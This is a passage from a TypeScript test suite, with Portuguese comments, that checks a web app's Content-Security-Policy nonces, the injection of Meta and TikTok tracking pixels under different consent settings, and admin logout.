      expect(String(r.headers['content-security-policy'])).not.toMatch(/script-src[^;]*unsafe-inline/);
      const r2 = await request(htmlApp).get('/'); // nonce novo a cada requisição
      expect(/<script nonce="([^"]+)">/.exec(r2.text)![1]).not.toBe(nonce);
      expect((await request(htmlApp).get('/privacidade')).text).toContain("fbq('init'"); // qualquer rota da SPA

      await put({ ...on, consentMode: 'after' }); // modo restrito: nada no HTML
      expect((await request(htmlApp).get('/')).text).not.toMatch(/fbq|ttq/);

      await put({ ...on, requireConsent: false }); // sem exigir consentimento: código base completo
      const full = (await request(htmlApp).get('/')).text;
      expect(full).toContain("fbq('init','2035882430423338');fbq('track','PageView');");
      expect(full).not.toContain('consent');
      expect(full).toContain('facebook.com/tr?id=2035882430423338&ev=PageView&noscript=1');

      await put({ ...off, meta: { enabled: true, pixelId: '2035882430423338', code: '' } }); // só Meta
      const onlyMeta = (await request(htmlApp).get('/')).text;
      expect(onlyMeta).toContain("fbq('init'"); expect(onlyMeta).not.toContain('ttq.load(');
      await put(off);
    } finally {
      config.clientDist = prev;
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  it('logout encerra a sessão', async () => {
    expect((await agent.post('/api/admin/auth/logout').set('x-csrf-token', csrf)).status).toBe(200);
    expect((await agent.get('/api/admin/dashboard')).status).toBe(401);
  });
});
